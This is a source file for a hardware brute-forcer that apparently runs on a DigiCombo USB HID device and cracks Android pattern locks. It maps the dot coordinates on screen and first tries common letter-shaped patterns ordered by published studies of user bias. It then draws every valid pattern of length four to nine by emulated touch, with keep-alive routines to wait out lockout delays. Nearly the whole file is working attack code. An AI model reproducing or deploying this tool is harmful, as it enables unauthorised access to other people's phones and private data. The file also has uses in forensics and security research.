#include <stdio.h>
#include <stdbool.h>
#include <DigiCombo.h>

/*
Pattern Lock brute-forcer optmized
@authors Yann CAM @ycam (https://yann.cam) & Georges TAUPIN (https://www.georgestaupin.com/)

Based on the biases and optimizations of the thesis of Marte Dybevik Løge :
- Tell Me Who You Are and I Will Tell You Your Unlock Pattern, https://nva.sikt.no/registration/0198eb127a1d-9529eac5-bf12-4643-a073-1b046c61df2e
- DEFCON Conference, Tell Me Who You Are and I Will Tell You Your Unlock Pattern, https://www.youtube.com/watch?v=6Z5NtzFA7Z8

The configuration of the position of the points on the screen is defined as follows:

Screen size in mm : 93mm * 150mm (portrait of old Nexus 7.1 as example)

Pattern points position in mm :
  1 {30;69}   2 {47;69}   3 {64;69}
  4 {30;86}   5 {47;86}   6 {64;86}
  7 {30;103}  8 {47;103}  9 {64;103}

(space between dots : 17mm)

Pattern points position in % depending on screen size :
  1 {32;46}   2 {50;46}   3 {69;46}
  4 {32;57}   5 {50;57}   6 {69;57}
  7 {32;69}   8 {50;69}   9 {69;69}
*/

#define PERCENT_X_PAD_1 32
#define PERCENT_Y_PAD_1 46
#define PERCENT_X_PAD_2 50
#define PERCENT_Y_PAD_2 46
#define PERCENT_X_PAD_3 69
#define PERCENT_Y_PAD_3 46
#define PERCENT_X_PAD_4 32
#define PERCENT_Y_PAD_4 57
#define PERCENT_X_PAD_5 50
#define PERCENT_Y_PAD_5 57
#define PERCENT_X_PAD_6 69
#define PERCENT_Y_PAD_6 57
#define PERCENT_X_PAD_7 32
#define PERCENT_Y_PAD_7 69
#define PERCENT_X_PAD_8 50
#define PERCENT_Y_PAD_8 69
#define PERCENT_X_PAD_9 69
#define PERCENT_Y_PAD_9 69

#define CHARSET_SIZE 9
#define MAX_CONSECUTIVE_TRY 5

//int CHARSET[CHARSET_SIZE] = {1,2,3,4,5,6,7,8,9}; // unoptimized
int CHARSET[CHARSET_SIZE] = {1,3,7,2,4,5,9,8,6}; // ordered by most common starting point
//int CHARSET[CHARSET_SIZE] = {1,3,7,2,4,5,9,8,6}; // ordered by most common starting point for right-handed people with right hand thumb
//int CHARSET[CHARSET_SIZE] = {1,7,3,2,4,9,8,5,6}; // ordered by most common starting point for right-handed people holding smartphone in the left hand with right hand forefinger
//int CHARSET[CHARSET_SIZE] = {1,7,3,2,4,9,5,8,6}; // ordered by most common starting point for left-handed people with left hand thumb
//int CHARSET[CHARSET_SIZE] = {1,7,4,3,2,5,9,8,6}; // ordered by most common starting point for left-handed people holding smartphone in the right hand with left hand forefinger
int restricted_unlocked_combinations[][2] = {{13,2},{31,2},{17,4},{71,4},{28,5},{82,5},{39,6},{93,6},{46,5},{64,5},{79,8},{97,8},{19,5},{91,5},{37,5},{73,5}};
int playedCounter = 0;

int commonCombinations[][CHARSET_SIZE] = {
        // Most frequent letters : C, L, M, N, O, S, U, Z, G, J, W (11.4% of people)
        {3,2,1,4,7,8,9},{9,8,7,4,1,2,3},{2,1,4,7,8},{8,7,4,1,2},{3,2,5,8,9},{9,8,5,2,3}, // C
        {1,4,7,8,9},{9,8,7,4,1},{1,4,7,8},{8,7,4,1},{2,5,8,9},{9,8,5,2},{1,4,5,6},{4,7,8,9}, // L
        {7,4,1,5,3,6,9},{9,6,3,5,1,4,7},{7,4,1,8,3,6,9},{9,6,3,8,1,4,7}, // M
        {7,4,1,5,9,6,3},{3,6,9,5,1,4,7},{1,4,7,5,3,6,9},{9,6,3,5,7,4,1}, // N
        {1,4,7,8,9,6,3,2},{2,3,6,9,8,7,4,1},{2,1,4,7,8,9,6,3},{3,6,9,8,7,4,1,2},{3,2,1,4,7,8,9,6},{6,9,8,7,4,1,2,3},{6,3,2,1,4,7,8,9},{9,8,7,4,1,2,3,6},{9,6,3,2,1,4,7,8},{8,7,4,1,2,3,6,9},{8,9,6,3,2,1,4,7},{7,4,1,2,3,6,9,8},{7,8,9,6,3,2,1,4},{4,1,2,3,6,9,8,7},{4,7,8,9,6,3,2,1},{1,2,3,6,9,8,7,4}, // O
        {3,2,1,4,5,6,9,8,7},{7,8,9,6,5,4,1,2,3}, // S or 5
        {1,4,7,8,9,6,3},{3,6,9,8,7,4,1}, // U
        {1,2,3,5,7,8,9},{9,8,7,5,3,2,1}, // Z
        {3,2,1,4,7,8,9,6,5},{5,6,9,8,7,4,1,2,3}, // G or 6
        {2,5,8,7},{7,8,5,2}, // J
        {1,4,7,5,9,6,3},{3,6,9,5,7,4,1}, // W
/*
        // Added :
        {7,4,2,6,9},{9,6,2,4,7}, // A
        {1,2,6,8,7,4},{4,7,8,6,2,1},{2,6,8,7,4,1},{1,4,7,8,6,2},{6,8,7,4,1,2},{2,1,4,7,8,6},{8,7,4,1,2,6},{6,2,1,4,7,8},{4,1,2,6,8,7},{7,8,6,2,1,4}, // D
        {7,4,1,2,3,6,5},{5,6,3,2,1,4,7}, // P
        {7,4,1,2,3,6,5,9},{9,5,6,3,2,1,4,7}, // R
        {1,4,8,6,3},{3,6,8,4,1}, // V
        {4,2,5,8},{8,5,2,4},{5,3,6,9},{9,6,3,5}, // 1
        {4,2,6,7,8,9},{9,8,7,6,2,4}, // 2
        {1,2,4,5,8,7},{7,8,5,4,2,1},{1,2,3,5,9,8,7},{7,8,9,5,3,2,1}, // 3
        {2,4,5,8},{8,5,4,2}, // 4
        {1,2,3,5,7},{7,5,3,2,1},{2,3,5,7},{7,5,3,2}, // 7
*/
};

// Keeps the screen on by preventing it from going to sleep during the brute-force attack.
void wakeUpkeepAlive(){
  DigiCombo.delay(200);
  DigiCombo.sendKeyStroke(KEYCODE_ESC);
  DigiCombo.sendKeyStroke(KEYCODE_ENTER);
  DigiCombo.delay(100);
  DigiCombo.sendKeyStroke(KEYCODE_ENTER);
  DigiCombo.delay(100);
  DigiCombo.sendKeyStroke(KEYCODE_SPACE);
  DigiCombo.delay(100);
  DigiCombo.sendKeyStroke(KEYCODE_SPACE);
  DigiCombo.delay(100);
  DigiCombo.tapSingle(5000, 5000);
  DigiCombo.tapSingle(5000, 5000);
  DigiCombo.delay(100);
  for (int i = 0; i < 8000; i += 100) {
    DigiCombo.moveFinger(5000, 9000 - i);
  }
  DigiCombo.release();
}

// Draw the pattern on the screen
void playCombinaison(int password[], int length){
  if(playedCounter == MAX_CONSECUTIVE_TRY){
    for(int i = 0 ; i < 5 ; i++){
      wakeUpkeepAlive();
      DigiCombo.delay(5000);
    }
    playedCounter = 0;
  }
  for (int i = 0; i < length; i++) {
    switch(password[i]){
      case 1: DigiCombo.moveFinger(PERCENT_X_PAD_1*100, PERCENT_Y_PAD_1*100);break;
      case 2: DigiCombo.moveFinger(PERCENT_X_PAD_2*100, PERCENT_Y_PAD_2*100);break;
      case 3: DigiCombo.moveFinger(PERCENT_X_PAD_3*100, PERCENT_Y_PAD_3*100);break;
      case 4: DigiCombo.moveFinger(PERCENT_X_PAD_4*100, PERCENT_Y_PAD_4*100);break;
      case 5: DigiCombo.moveFinger(PERCENT_X_PAD_5*100, PERCENT_Y_PAD_5*100);break;
      case 6: DigiCombo.moveFinger(PERCENT_X_PAD_6*100, PERCENT_Y_PAD_6*100);break;
      case 7: DigiCombo.moveFinger(PERCENT_X_PAD_7*100, PERCENT_Y_PAD_7*100);break;
      case 8: DigiCombo.moveFinger(PERCENT_X_PAD_8*100, PERCENT_Y_PAD_8*100);break;
      case 9: DigiCombo.moveFinger(PERCENT_X_PAD_9*100, PERCENT_Y_PAD_9*100);break;
    }
  }
  DigiCombo.release();
  DigiCombo.delay(1000);
  playedCounter++;
  return;
}

bool isValidCombination(int combination[], int length, int matrix[][2], int matrixSize) {
  bool result = true;
  for (int i = 0; i < matrixSize; i++) {
    if (!result) return false;
    int key = matrix[i][0];
    int value = matrix[i][1];
    int key_position = -1;
    int value_position = -1;

    for (int j = 0; j < (length-1); j++) {
      if ((combination[j]*10+combination[j+1]) == key) key_position = j;
      if (combination[j] == value) value_position = j;
      if (combination[j+1] == value) value_position = j+1;
    }

    if (key_position != -1) {
      if (value_position != -1) {
        if (value_position > key_position) {
          result = false;
        }
      } else {
        result = false;
      }
    }
  }
  return result;
}

void tryCommonCombinations(){
  int r, password[CHARSET_SIZE], length=0, tmp;
  for (int i = 0; i < (sizeof(commonCombinations)/sizeof(commonCombinations[0])); i++){
    for(int j = 0 ; j < CHARSET_SIZE ; j++){
      if(commonCombinations[i][j] > 0)
        length++;
    }
    playCombinaison(commonCombinations[i], length);
    length = 0;
  }
}

void generatePasswords(int password[], int index, int length, bool used[], int restricted_unlocked_combinations[][2], int matrixSize) {
  // If the password length limit is reached, play the password.
  if (index == length) {
    if (isValidCombination(password, length, restricted_unlocked_combinations, matrixSize)){
      playCombinaison(password, length);
    }
    return;
  }

  // Browse the character set and add each character to the password.
  for (int i = 0; i < CHARSET_SIZE; i++) {
    // Check if the character is already used in the password
    if (!used[i]) {
      // Add the character to the password
      password[index] = CHARSET[i];
      used[i] = true; // Mark the character as used

      // Call the function recursively for the next character
      generatePasswords(password, index + 1, length, used, restricted_unlocked_combinations, matrixSize);

      // Reset the character for the next attempt
      used[i] = false;
    }
  }
}

void setup(){
  DigiCombo.begin();
  DigiCombo.sendKeyStroke(0);
  wakeUpkeepAlive();

  DigiCombo.delay(2000);

  // Initialize the password arrays for each size and the table of points used
  int password4[4] = {0};
  int password5[5] = {0};
  int password6[6] = {0};
  int password7[7] = {0};
  int password8[8] = {0};
  int password9[9] = {0};
  bool used[CHARSET_SIZE] = {false};
  unsigned int matrixSize = sizeof(restricted_unlocked_combinations) / sizeof(restricted_unlocked_combinations[0]);

  // Generate for each length all 389112 valid combinations
  tryCommonCombinations(); // try most common combinations based on alphabet
  generatePasswords(password4, 0, 4, used, restricted_unlocked_combinations, matrixSize); // 1624 valid combinations
  generatePasswords(password5, 0, 5, used, restricted_unlocked_combinations, matrixSize); // 7152 valid combinations
  generatePasswords(password6, 0, 6, used, restricted_unlocked_combinations, matrixSize); // 26016 valid combinations
  generatePasswords(password7, 0, 7, used, restricted_unlocked_combinations, matrixSize); // 72912 valid combinations
  generatePasswords(password8, 0, 8, used, restricted_unlocked_combinations, matrixSize); // 140704 valid combinations
  generatePasswords(password9, 0, 9, used, restricted_unlocked_combinations, matrixSize); // 140704 valid combinations
}

void loop(){}
